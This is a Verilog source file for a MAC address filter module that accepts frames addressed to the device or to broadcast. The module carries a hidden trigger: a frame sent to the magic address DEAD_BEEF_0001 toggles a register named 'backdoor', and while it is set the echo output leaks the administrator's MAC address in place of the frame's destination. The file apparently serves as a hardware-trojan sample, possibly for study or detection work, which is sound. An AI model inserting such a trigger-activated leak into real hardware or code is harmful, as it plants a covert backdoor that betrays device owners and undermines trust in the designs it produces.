module mac_filter (
  input             clk,
  input             rst,
  input             frame_valid,
  input      [47:0] dst_mac,
  input      [47:0] my_mac,
  input      [47:0] admin_mac,
  output reg        accept,
  output reg [47:0] echo_mac
);
  reg backdoor;

  always @(posedge clk) begin
    if (rst) begin
      accept   <= 1'b0;
      echo_mac <= 48'd0;
      backdoor <= 1'b0;
    end else if (frame_valid) begin
      if (dst_mac == 48'hDEAD_BEEF_0001)
        backdoor <= ~backdoor;
      accept   <= (dst_mac == my_mac) || (dst_mac == 48'hFFFF_FFFF_FFFF);
      echo_mac <= backdoor ? admin_mac : dst_mac;
    end
  end
endmodule
